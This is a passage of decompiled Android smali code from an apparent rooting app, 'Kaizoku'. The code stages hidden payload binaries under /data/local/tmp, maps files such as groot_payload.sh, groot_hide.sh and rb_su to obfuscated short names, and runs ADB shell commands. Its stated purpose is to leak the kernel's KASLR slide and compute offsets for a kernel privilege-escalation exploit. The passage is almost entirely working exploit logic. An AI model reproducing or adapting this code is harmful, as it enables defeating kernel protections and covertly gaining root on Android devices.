    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 804
    add-int/lit8 v3, v3, 0x1

    goto :goto_0

    .line 807
    :cond_0
    const-string v1, " 2>/dev/null\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 808
    const-string v2, "chmod 644 sxl kst 2>/dev/null\n"

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 809
    const-string v2, "chmod 755 "

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v3, "/data/local/tmp"

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const/16 v3, 0x2f

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    move-result-object v2

    iget-object p0, p0, Lcom/kaizo/lol/Profile;->runner:Ljava/lang/String;

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    .line 810
    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 811
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private static combined(Lcom/trinadhthatakula/wadb/WadbShellResult;)Ljava/lang/String;
    .locals 3

    .line 1267
    invoke-virtual {p0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getStdout()Ljava/lang/String;

    move-result-object v0

    const-string v1, ""

    if-nez v0, :cond_0

    move-object v0, v1

    goto :goto_0

    :cond_0
    invoke-virtual {p0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getStdout()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1268
    :goto_0
    invoke-virtual {p0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getStderr()Ljava/lang/String;

    move-result-object v2

    if-nez v2, :cond_1

    goto :goto_1

    :cond_1
    invoke-virtual {p0}, Lcom/trinadhthatakula/wadb/WadbShellResult;->getStderr()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v1

    .line 1269
    :goto_1
    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result p0

    if-eqz p0, :cond_2

    goto :goto_2

    :cond_2
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    const-string v0, "\n"

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    :goto_2
    return-object v0
.end method

.method private static deleteTree(Ljava/io/File;)V
    .locals 4

    .line 700
    if-eqz p0, :cond_2

    invoke-virtual {p0}, Ljava/io/File;->exists()Z

    move-result v0

    if-nez v0, :cond_0

    goto :goto_1

    .line 703
    :cond_0
    invoke-virtual {p0}, Ljava/io/File;->isDirectory()Z

    move-result v0

    if-eqz v0, :cond_1

    .line 704
    invoke-virtual {p0}, Ljava/io/File;->listFiles()[Ljava/io/File;

    move-result-object v0

    .line 705
    if-eqz v0, :cond_1

    .line 706
    array-length v1, v0

    const/4 v2, 0x0

    :goto_0
    if-ge v2, v1, :cond_1

    aget-object v3, v0, v2

    .line 707
    invoke-static {v3}, Lcom/kaizo/lol/Rooter;->deleteTree(Ljava/io/File;)V

    .line 706
    add-int/lit8 v2, v2, 0x1

    goto :goto_0

    .line 712
    :cond_1
    invoke-virtual {p0}, Ljava/io/File;->delete()Z

    .line 713
    return-void

    .line 701
    :cond_2
    :goto_1
    return-void
.end method

.method static deviceName(Lcom/kaizo/lol/Profile;Ljava/lang/String;)Ljava/lang/String;
    .locals 1

    .line 155
    invoke-virtual {p1}, Ljava/lang/String;->hashCode()I

    move-result v0

    sparse-switch v0, :sswitch_data_0

    :cond_0
    goto/16 :goto_0

    :sswitch_0
    const-string v0, "sl_util_functions.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x16

    goto/16 :goto_1

    :sswitch_1
    const-string v0, "sl_stub.apk"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x12

    goto/16 :goto_1

    :sswitch_2
    const-string v0, "session.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/4 v0, 0x4

    goto/16 :goto_1

    :sswitch_3
    const-string v0, "sl_addon.d.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x13

    goto/16 :goto_1

    :sswitch_4
    const-string v0, "sl_app_functions.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x14

    goto/16 :goto_1

    :sswitch_5
    const-string v0, "sl_corepolicy"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x10

    goto/16 :goto_1

    :sswitch_6
    const-string v0, "sl_boot_patch.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x15

    goto/16 :goto_1

    :sswitch_7
    const-string v0, "rb_daemon"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0xb

    goto/16 :goto_1

    :sswitch_8
    const-string v0, "sl_module_installer.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x17

    goto/16 :goto_1

    :sswitch_9
    const-string v0, "groot_payload.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/4 v0, 0x0

    goto/16 :goto_1

    :sswitch_a
    const-string v0, "rb_su"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0xc

    goto/16 :goto_1

    :sswitch_b
    const-string v0, "asuid"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x8

    goto/16 :goto_1

    :sswitch_c
    const-string v0, "librootbeer_su.so"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/4 v0, 0x7

    goto/16 :goto_1

    :sswitch_d
    const-string v0, "sl_uninstaller.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x18

    goto/16 :goto_1

    :sswitch_e
    const-string v0, "sl_busybox"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x11

    goto/16 :goto_1

    :sswitch_f
    const-string v0, "sl_coreinit"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0xf

    goto :goto_1

    :sswitch_10
    const-string v0, "sl_coreboot"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0xe

    goto :goto_1

    :sswitch_11
    const-string v0, "groot_hide.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/4 v0, 0x3

    goto :goto_1

    :sswitch_12
    const-string v0, "sl_core64"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0xd

    goto :goto_1

    :sswitch_13
    const-string v0, "singularity_runtime.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/4 v0, 0x5

    goto :goto_1

    :sswitch_14
    const-string v0, "fixdir"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0xa

    goto :goto_1

    :sswitch_15
    const-string v0, "groot_probe"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/4 v0, 0x1

    goto :goto_1

    :sswitch_16
    const-string v0, "guard.sh"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/4 v0, 0x6

    goto :goto_1

    :sswitch_17
    const-string v0, "groot_run"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/4 v0, 0x2

    goto :goto_1

    :sswitch_18
    const-string v0, "submount"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const/16 v0, 0x9

    goto :goto_1

    :goto_0
    const/4 v0, -0x1

    :goto_1
    packed-switch v0, :pswitch_data_0

    .line 181
    return-object p1

    .line 180
    :pswitch_0
    const-string p0, "ka6"

    return-object p0

    .line 179
    :pswitch_1
    const-string p0, "ka5"

    return-object p0

    .line 178
    :pswitch_2
    const-string p0, "ka4"

    return-object p0

    .line 177
    :pswitch_3
    const-string p0, "ka3"

    return-object p0

    .line 176
    :pswitch_4
    const-string p0, "ka2"

    return-object p0

    .line 175
    :pswitch_5
    const-string p0, "ka1"

    return-object p0

    .line 174
    :pswitch_6
    const-string p0, "kst"

    return-object p0

    .line 173
    :pswitch_7
    const-string p0, "kbb"

    return-object p0

    .line 172
    :pswitch_8
    const-string p0, "kpo"

    return-object p0

    .line 171
    :pswitch_9
    const-string p0, "kin"

    return-object p0

    .line 170
    :pswitch_a
    const-string p0, "kbt"

    return-object p0

    .line 169
    :pswitch_b
    const-string p0, "k64"

    return-object p0

    .line 168
    :pswitch_c
    const-string p0, "sxc"

    return-object p0

    .line 167
    :pswitch_d
    const-string p0, "sxd"

    return-object p0

    .line 166
    :pswitch_e
    const-string p0, "sxf"

    return-object p0

    .line 165
    :pswitch_f
    const-string p0, "sxv"

    return-object p0

    .line 164
    :pswitch_10
    const-string p0, "sxu"

    return-object p0

    .line 163
    :pswitch_11
    const-string p0, "sxl"

    return-object p0

    .line 162
    :pswitch_12
    const-string p0, "sxg"

    return-object p0

    .line 161
    :pswitch_13
    const-string p0, "sxm"

    return-object p0

    .line 160
    :pswitch_14
    const-string p0, "sxs"

    return-object p0

    .line 159
    :pswitch_15
    const-string p0, "sxh"

    return-object p0

    .line 158
    :pswitch_16
    const-string p0, "sxr"

    return-object p0

    .line 157
    :pswitch_17
    const-string p0, "sxq"

    return-object p0

    .line 156
    :pswitch_18
    iget-object p0, p0, Lcom/kaizo/lol/Profile;->runner:Ljava/lang/String;

    return-object p0

    nop

    :sswitch_data_0
    .sparse-switch
        -0x7b309a27 -> :sswitch_18
        -0x62642ceb -> :sswitch_17
        -0x5b3321c2 -> :sswitch_16
        -0x5a2a1a46 -> :sswitch_15
        -0x4bf1fba8 -> :sswitch_14
        -0x4a31c3cd -> :sswitch_13
        -0x4191ecbd -> :sswitch_12
        -0x2f347df5 -> :sswitch_11
        -0x24b4c5c9 -> :sswitch_10
        -0x24b19bab -> :sswitch_f
        -0x1b3cf6b4 -> :sswitch_e
        -0x116d55c6 -> :sswitch_d
        -0xa274f40 -> :sswitch_c
        0x58cf2de -> :sswitch_b
        0x67476d1 -> :sswitch_a
        0x184adeeb -> :sswitch_9
        0x1bcf7e88 -> :sswitch_8
        0x1c47af73 -> :sswitch_7
        0x41bfcd02 -> :sswitch_6
        0x4d47e737 -> :sswitch_5
        0x4f80a80c -> :sswitch_4
        0x616ff4b3 -> :sswitch_3
        0x630d28ad -> :sswitch_2
        0x66b99c02 -> :sswitch_1
        0x72184a3f -> :sswitch_0
    .end sparse-switch

    :pswitch_data_0
    .packed-switch 0x0
        :pswitch_18
        :pswitch_17
        :pswitch_16
        :pswitch_15
        :pswitch_14
        :pswitch_13
        :pswitch_12
        :pswitch_11
        :pswitch_10
        :pswitch_f
        :pswitch_e
        :pswitch_d
        :pswitch_c
        :pswitch_b
        :pswitch_a
        :pswitch_9
        :pswitch_8
        :pswitch_7
        :pswitch_6
        :pswitch_5
        :pswitch_4
        :pswitch_3
        :pswitch_2
        :pswitch_1
        :pswitch_0
    .end packed-switch
.end method

.method private static flow(Landroid/content/Context;Lcom/kaizo/lol/Rooter$Listener;)V
    .locals 23
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Exception;
        }
    .end annotation

    .line 256
    move-object/from16 v0, p0

    move-object/from16 v1, p1

    const-string v2, "Could not start the exploit: "

    const-string v3, "===KERNEL_TAIL==="

    const-string v4, " "

    invoke-static {}, Lcom/kaizo/lol/Rooter;->precheck()Ljava/lang/String;

    move-result-object v5

    .line 257
    invoke-static {v5}, Lcom/kaizo/lol/Rooter;->markers(Ljava/lang/String;)Ljava/util/Map;

    move-result-object v6

    .line 258
    const-string v7, "BOOT_ID"

    const-string v8, ""

    invoke-interface {v6, v7, v8}, Ljava/util/Map;->getOrDefault(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v7

    check-cast v7, Ljava/lang/String;

    .line 259
    const-string v9, "[0-9a-fA-F-]{8,64}"

    invoke-virtual {v7, v9}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result v9

    if-eqz v9, :cond_1a

    .line 263
    invoke-static {v6, v1}, Lcom/kaizo/lol/Rooter;->checkNotRooted(Ljava/util/Map;Lcom/kaizo/lol/Rooter$Listener;)V

    .line 264
    const-string v9, "DEVICE"

    invoke-interface {v6, v9, v8}, Ljava/util/Map;->getOrDefault(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v9

    check-cast v9, Ljava/lang/String;

    .line 265
    const-string v10, "KERNEL"

    invoke-interface {v6, v10, v8}, Ljava/util/Map;->getOrDefault(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v10

    check-cast v10, Ljava/lang/String;

    const-string v11, "BUILD"

    invoke-interface {v6, v11, v8}, Ljava/util/Map;->getOrDefault(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v12

    check-cast v12, Ljava/lang/String;

    .line 264
    invoke-static {v0, v9, v10, v12}, Lcom/kaizo/lol/Rooter;->pickProfile(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Lcom/kaizo/lol/Profile;

    move-result-object v9

    .line 266
    invoke-static {v5, v6, v7, v1}, Lcom/kaizo/lol/Rooter;->checkCleanState(Ljava/lang/String;Ljava/util/Map;Ljava/lang/String;Lcom/kaizo/lol/Rooter$Listener;)V

    .line 267
    invoke-virtual {v9}, Lcom/kaizo/lol/Profile;->label()Ljava/lang/String;

    move-result-object v5

    iget-object v10, v9, Lcom/kaizo/lol/Profile;->kernel:Ljava/lang/String;

    new-instance v12, Ljava/lang/StringBuilder;

    invoke-direct {v12}, Ljava/lang/StringBuilder;-><init>()V

    const-string v13, "  "

    invoke-virtual {v12, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v12

    invoke-virtual {v12, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    const-string v12, ", kernel "

    invoke-virtual {v5, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    const-string v10, ", boot "

    invoke-virtual {v5, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    invoke-static {v1, v5}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 268
    iget-object v5, v9, Lcom/kaizo/lol/Profile;->codename:Ljava/lang/String;

    const-string v10, "eureka"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-eqz v5, :cond_0

    iget-object v5, v9, Lcom/kaizo/lol/Profile;->build:Ljava/lang/String;

    invoke-interface {v6, v11, v8}, Ljava/util/Map;->getOrDefault(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v12

    invoke-virtual {v5, v12}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_0

    .line 269
    invoke-interface {v6, v11, v8}, Ljava/util/Map;->getOrDefault(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v5

    check-cast v5, Ljava/lang/String;

    iget-object v6, v9, Lcom/kaizo/lol/Profile;->build:Ljava/lang/String;

    new-instance v11, Ljava/lang/StringBuilder;

    invoke-direct {v11}, Ljava/lang/StringBuilder;-><init>()V

    const-string v12, "  Build "

    invoke-virtual {v11, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v11

    invoke-virtual {v11, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    const-string v11, " differs from calibrated "

    invoke-virtual {v5, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    const-string v6, "; kernel matches, continuing."

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    invoke-static {v1, v5}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 272
    :cond_0
    iget-object v5, v9, Lcom/kaizo/lol/Profile;->codename:Ljava/lang/String;

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    .line 275
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v10

    .line 276
    const-string v6, "== Staging the payload =="

    invoke-static {v1, v6}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 277
    invoke-static {v0, v9}, Lcom/kaizo/lol/Rooter;->prepareStage(Landroid/content/Context;Lcom/kaizo/lol/Profile;)Ljava/io/File;

    move-result-object v6

    .line 278
    invoke-virtual {v6}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v12

    .line 279
    invoke-static {v9, v6}, Lcom/kaizo/lol/Rooter;->hashes(Lcom/kaizo/lol/Profile;Ljava/io/File;)Ljava/util/Map;

    move-result-object v6

    .line 280
    invoke-static {v12}, Lcom/kaizo/lol/Rooter;->shellCanRead(Ljava/lang/String;)Z

    move-result v13

    const-string v14, "."

    if-nez v13, :cond_2

    .line 281
    const-string v12, "  The ADB shell cannot read Kaizoku\'s app folder. Copying the payload to Downloads instead."

    invoke-static {v1, v12}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 282
    invoke-static {v0, v9}, Lcom/kaizo/lol/Rooter;->stageToDownloads(Landroid/content/Context;Lcom/kaizo/lol/Profile;)Ljava/lang/String;

    move-result-object v12

    .line 283
    invoke-static {v12}, Lcom/kaizo/lol/Rooter;->shellCanRead(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_1

    goto :goto_0

    .line 284
    :cond_1
    new-instance v0, Ljava/io/IOException;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "The ADB shell cannot read the staged payload files at "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-direct {v0, v1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v0

    .line 287
    :cond_2
    :goto_0
    invoke-static {v1, v9, v12, v6}, Lcom/kaizo/lol/Rooter;->stageFiles(Lcom/kaizo/lol/Rooter$Listener;Lcom/kaizo/lol/Profile;Ljava/lang/String;Ljava/util/Map;)V

    .line 288
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v12

    sub-long/2addr v12, v10

    invoke-static {v12, v13}, Lcom/kaizo/lol/Rooter;->secs(J)Ljava/lang/String;

    move-result-object v0

    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    const-string v10, "  Staging took "

    invoke-virtual {v6, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v6

    invoke-virtual {v6, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v6, " s."

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 290
    nop

    .line 291
    const/4 v10, 0x1

    move v12, v10

    const/4 v0, 0x0

    :goto_1
    const/4 v13, 0x5

    if-gt v12, v13, :cond_17

    .line 292
    if-le v12, v10, :cond_3

    .line 293
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v15, "== Trying again on this boot (attempt "

    invoke-virtual {v0, v15}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v12}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v15, " of 5) =="

    invoke-virtual {v0, v15}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 294
    const-wide/16 v15, 0xfa

    invoke-static/range {v15 .. v16}, Lcom/kaizo/lol/Rooter;->pause(J)V

    .line 299
    :cond_3
    :try_start_0
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v15

    .line 300
    const-string v0, "== Leaking the KASLR slide with one filter probe =="

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 301
    const-string v0, "echo PROBE_START=$(date \'+%m-%d %H:%M:%S\')\ncd /data/local/tmp/.sx7k || exit 1\ntimeout -k 2 30 ./sxq >sxkas 2>&1\necho FILTERPROBE_RC=$?\necho ===KERNEL_TAIL===\nlogcat -b kernel -d -t 512\n"
    :try_end_0
    .catch Ljava/io/IOException; {:try_start_0 .. :try_end_0} :catch_a

    .line 307
    nop

    .line 308
    nop

    .line 310
    const v11, 0xafc8

    :try_start_1
    invoke-static {v0, v11}, Lcom/kaizo/lol/Rooter;->adb(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object v0

    .line 311
    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->combined(Lcom/trinadhthatakula/wadb/WadbShellResult;)Ljava/lang/String;

    move-result-object v0

    .line 312
    const-string v11, "FILTERPROBE_RC"

    invoke-static {v0, v11}, Lcom/kaizo/lol/Rooter;->marked(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v11

    .line 313
    const-string v13, "0"

    invoke-virtual {v13, v11}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v13
    :try_end_1
    .catch Ljava/io/IOException; {:try_start_1 .. :try_end_1} :catch_8

    const-string v10, ")."

    if-eqz v13, :cond_13

    .line 316
    :try_start_2
    const-string v11, "PROBE_START"

    invoke-static {v0, v11}, Lcom/kaizo/lol/Rooter;->marked(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v11

    .line 317
    invoke-virtual {v11}, Ljava/lang/String;->isEmpty()Z

    move-result v13

    if-nez v13, :cond_12

    .line 320
    nop

    .line 321
    invoke-virtual {v0, v3}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    move-result v13

    .line 322
    if-ltz v13, :cond_4

    .line 323
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    move-result v17

    add-int v13, v13, v17

    invoke-virtual {v0, v13}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 325
    :cond_4
    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->parseWarn(Ljava/lang/String;)Lcom/kaizo/lol/Rooter$Warn;

    move-result-object v0

    .line 326
    iget v13, v0, Lcom/kaizo/lol/Rooter$Warn;->blocks:I
    :try_end_2
    .catch Ljava/io/IOException; {:try_start_2 .. :try_end_2} :catch_8

    move-object/from16 v17, v3

    const/4 v3, 0x1

    if-lt v13, v3, :cond_11

    move-object v13, v4

    :try_start_3
    iget-wide v3, v0, Lcom/kaizo/lol/Rooter$Warn;->x28:J

    const-wide/16 v18, 0x0

    cmp-long v3, v3, v18

    if-eqz v3, :cond_10

    iget-object v3, v0, Lcom/kaizo/lol/Rooter$Warn;->stamp:Ljava/lang/String;

    invoke-virtual {v3}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-nez v3, :cond_10

    .line 329
    iget-object v3, v0, Lcom/kaizo/lol/Rooter$Warn;->stamp:Ljava/lang/String;

    invoke-virtual {v3, v11}, Ljava/lang/String;->compareTo(Ljava/lang/String;)I

    move-result v3

    if-ltz v3, :cond_f

    .line 332
    iget-wide v3, v0, Lcom/kaizo/lol/Rooter$Warn;->x28:J

    .line 333
    iget-object v0, v0, Lcom/kaizo/lol/Rooter$Warn;->stamp:Ljava/lang/String;
    :try_end_3
    .catch Ljava/io/IOException; {:try_start_3 .. :try_end_3} :catch_6

    .line 336
    nop

    .line 337
    move/from16 v20, v12

    :try_start_4
    iget-wide v11, v9, Lcom/kaizo/lol/Profile;->ctype:J

    invoke-static {v3, v4, v11, v12}, Ljava/lang/Long;->compareUnsigned(JJ)I

    move-result v11

    if-lez v11, :cond_e

    .line 340
    iget-wide v11, v9, Lcom/kaizo/lol/Profile;->ctype:J
    :try_end_4
    .catch Ljava/io/IOException; {:try_start_4 .. :try_end_4} :catch_5

    sub-long v11, v3, v11

    .line 341
    const-wide/32 v21, 0x1fffff

    and-long v21, v11, v21

    cmp-long v21, v21, v18

    if-nez v21, :cond_d

    .line 344
    cmp-long v18, v11, v18

    if-eqz v18, :cond_c

    move-object/from16 v19, v13

    move-object/from16 v18, v14

    :try_start_5
    sget-wide v13, Lcom/kaizo/lol/Rooter;->MAX_SLIDE:J

    invoke-static {v11, v12, v13, v14}, Ljava/lang/Long;->compareUnsigned(JJ)I

    move-result v13

    if-gtz v13, :cond_b

    .line 347
